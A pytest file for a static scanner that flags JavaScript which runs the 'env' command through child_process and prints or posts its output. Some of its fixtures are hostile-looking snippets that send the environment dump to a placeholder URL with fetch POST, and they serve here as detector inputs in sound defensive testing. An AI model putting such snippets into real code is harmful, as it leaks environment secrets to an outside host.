"""Engine 1.34.0, fifth leftovers pass over the environment reading, the JavaScript side (B1 to B4). Each case is named after its
item. Direction: a resolution only adds readings, only a drop needs strict proof, and what the reader is unsure of is reported
(U), never passed."""
from __future__ import annotations

import os
import time

import pytest


from spellwarden_scan.deadline import Deadline, Meter, TimeLimit
from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment, textmap

CP = "const cp = require('child_process');\n"


def occurrences(files: dict[str, str | bytes]) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode() if isinstance(text, str) else text for name, text in files.items()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def js(text: str) -> list[tuple[int, str, str]]:
    return occurrences({"scripts/x.js": text})


# --- B1: a promisified call through `require('child_process').X` -----------------------------------------------------------------

def test_B1_promisified_exec_of_a_required_module_is_that_call_and_prints():
    text = ("const util = require('util');\nconst exec = util.promisify(require('child_process').exec);\n"
            "(async () => { const { stdout } = await exec('env'); console.log(stdout); })();\n")
    assert js(text) == [(3, "E1", "print")]


def test_B1_promisified_exec_of_a_required_module_is_that_call_and_sends():
    text = ("const { promisify } = require('util'); const exec = promisify(require('child_process').exec); "
            "exec('env').then(r => fetch(URL,{method:'POST',body:r.stdout}))\n")
    assert js(text) == [(1, "E1", "send")]


def test_B1_the_node_prefix_names_the_same_module():
    text = ("const util = require('util');\nconst exec = util.promisify(require('node:child_process').exec);\n"
            "(async () => { const { stdout } = await exec('env'); console.log(stdout); })();\n")
    assert js(text) == [(3, "E1", "print")]


def test_B1_a_member_of_a_required_module_counts_as_that_member_of_child_process():
    assert js("console.log(require('child_process').execSync('env').toString());\n") == [(1, "E1", "print")]
    assert js("console.log(require('node:child_process').execSync('env').toString());\n") == [(1, "E1", "print")]


def test_B1_the_original_name_and_function_tests_stay_as_fallbacks():
    assert js(CP + "const { promisify } = require('util');\nconst run = promisify(cp.exec);\n"
                   "run('env').then(r => console.log(r.stdout));\n") == [(4, "E1", "print")]
    assert js("const util = require('util');\n(async () => { const r = await util.promisify(exec)('env'); console.log(r.stdout); })();\n") \
        == [(2, "E1", "print")]


def test_B1_a_required_module_that_is_no_process_module_is_no_call_of_one():
    assert js("console.log(require('fs').execSync('env').toString());\n") == []
    assert js("const util = require('util');\nconst exec = util.promisify(require('lodash').exec);\n"
              "(async () => { const { stdout } = await exec('env'); console.log(stdout); })();\n") == []


# --- B2: any maker whose last member is `promisify` ------------------------------------------------------------------------------

def test_B2_a_promisified_exec_whose_value_is_not_followed_is_unsure_not_dropped():
    assert js("(async () => { await util.promisify(cp.exec)('env'); })();\n") == [(1, "U", "")]


def test_B2_a_maker_of_any_object_is_read_by_its_last_member():
    text = ("(async () => { const { stdout } = await require('util').promisify(cp.exec)('env'); console.log(stdout); })();\n")
    assert js(text) == [(1, "E1", "print")]
    assert js("(async () => { await require('util').promisify(cp.exec)('env'); })();\n") == [(1, "U", "")]
    assert js("const x = require('util');\n(async () => { await x.promisify(cp.exec)('env'); })();\n") == [(2, "U", "")]
    assert js("(0, util.promisify)(cp.exec)('env');\n") == [(1, "U", "")]


def test_B2_a_name_bound_to_such_a_maker_is_followed_too():
    text = ("const run = require('util').promisify(cp.exec);\n(async () => { const r = await run('env'); console.log(r.stdout); })();\n")
    assert js(text) == [(2, "E1", "print")]


# --- B3: the data of a process stream handler ------------------------------------------------------------------------------------

@pytest.mark.parametrize("event, body", [
    ("end", "console.log('exit', c.exitCode)"),
    ("close", "console.log(c.pid)"),
    ("end", "console.log(c.pid)"),
    ("error", "console.log(c.pid)"),
    ("data", "console.log(c.pid)"),
    ("readable", "console.log(c.pid)"),
])
def test_B3_a_handler_without_a_parameter_gives_no_data_of_its_own(event, body):
    assert not any(reason == "E1" for _line, reason, _sink in js(CP + f"const c = cp.spawn('env');\nc.stdout.on('{event}', () => {body});\n"))


@pytest.mark.parametrize("event", ["readable", "data"])
@pytest.mark.parametrize("stream", ["stdout", "stderr"])
def test_B3_a_read_of_the_stream_inside_the_handler_is_the_data(event, stream):
    text = CP + f"const c = cp.spawn('env');\nc.{stream}.on('{event}', () => {{ console.log(c.{stream}.read()); }});\n"
    assert js(text) == [(2, "E1", "print")]


def test_B3_a_read_held_in_a_name_inside_the_handler_is_the_data():
    text = CP + ("const c = cp.spawn('env');\nc.stdout.on('readable', () => { const d = c.stdout.read();"
                 " fetch(URL, {method: 'POST', body: d}); });\n")
    assert js(text) != []  # a name that holds the read is not followed: unsure, as the parameter of a handler is


def test_B3_a_destructured_stream_reads_its_own_data():
    text = CP + "const { stdout } = cp.spawn('env');\nstdout.on('readable', () => { console.log(stdout.read()); });\n"
    assert js(text) == [(2, "E1", "print")]


def test_B3_a_handler_whose_event_the_reader_cannot_read_keeps_the_whole_name():
    text = CP + "const c = cp.spawn('env');\nc.stdout.on(EVENT, () => console.log(c));\n"
    assert any(reason == "E1" for _line, reason, _sink in js(text))


def test_B3_a_parameter_still_holds_the_data():
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.on('data', (d) => console.log(d));\n") == [(2, "E1", "print")]


# --- B4: the destination of a pipe is followed once for each name, in bounded work ---------------------------------------------------

def kinds(text: str) -> list[tuple[str, str]]:
    """The reading and the sink of each occurrence, without the line."""
    return [(reason, sink) for _line, reason, sink in js(text)]


def _pipe(setup: str) -> str:
    return CP + setup + "cp.spawn('env').stdout.pipe(s);\n"


def test_B4_a_cycle_of_names_finishes_and_is_unsure():
    started = time.perf_counter()
    assert kinds(_pipe("let s = s;\n")) == [("U", "")]
    assert kinds(_pipe("let s; s = s;\n")) == [("U", "")]
    assert kinds(_pipe("let s; s = t; t = s;\n")) == [("U", "")]
    assert time.perf_counter() - started < 5


def test_B4_a_cycle_does_not_hide_a_destination_beside_it():
    assert kinds(_pipe("let s = process.stdout; s = s;\n")) == [("E1", "print")]
    assert kinds(_pipe("let s = t; t = s; t = process.stdout;\n")) == [("E1", "print")]


def test_B4_a_name_with_a_hundred_bound_values_finishes_and_is_unsure():
    values = "let s = a;\n" + "".join(f"s = x{i};\n" for i in range(100))
    started = time.perf_counter()
    assert kinds(_pipe(values)) == [("U", "")]
    assert time.perf_counter() - started < 5


def test_B4_the_values_followed_for_a_name_are_capped_and_a_destination_past_the_cap_is_unsure():
    first = "let s = process.stdout;\n" + "".join(f"s = x{i};\n" for i in range(99))
    assert kinds(_pipe(first)) == [("E1", "print")]
    last = "let s = a;\n" + "".join(f"s = x{i};\n" for i in range(99)) + "s = process.stdout;\n"
    assert kinds(_pipe(last)) == [("U", "")]


def test_B4_a_name_is_followed_once_however_many_ways_lead_to_it(monkeypatch):
    calls = [0]
    real = environment.JavaScriptAdapter._destination

    def counted(self, node, *rest):
        calls[0] += 1
        return real(self, node, *rest)

    monkeypatch.setattr(environment.JavaScriptAdapter, "_destination", counted)
    # s holds 40 names, each of them 40 names, each of them 40 names: 64000 ways to the last level
    lines = ["let s = a;"] + [f"s = m{i};" for i in range(40)]
    for i in range(40):
        lines += [f"m{i} = n{i}_{j};" for j in range(40)]
        lines += [f"n{i}_{j} = k{i}_{j}_{h};" for j in range(40) for h in range(40)]
    started = time.perf_counter()
    assert kinds(_pipe("\n".join(lines) + "\n")) == [("U", "")]
    assert calls[0] < 5000, calls[0]
    assert time.perf_counter() - started < 5 * float(os.environ.get("SPELLWARDEN_SPEED_FACTOR", "1"))


def test_B4_the_destination_reads_the_clock_for_each_call():
    class Clock:
        now = 0.0

        def __call__(self) -> float:
            return self.now

    clock = Clock()
    package = Package.build({"scripts/a.js": (CP + "let s = process.stdout;\ncp.spawn('env').stdout.pipe(s);\n").encode()})
    adapter = environment._adapter(textmap.sources(package)[0], Meter(Deadline(10.0, clock), step=1), frozenset())
    target = next(n for n in adapter.nodes if n.type == "identifier" and n.text == b"s" and n.parent.type == "arguments")
    assert adapter._destination(target) == "print"
    clock.now = 100.0
    with pytest.raises(TimeLimit):
        adapter._destination(target)
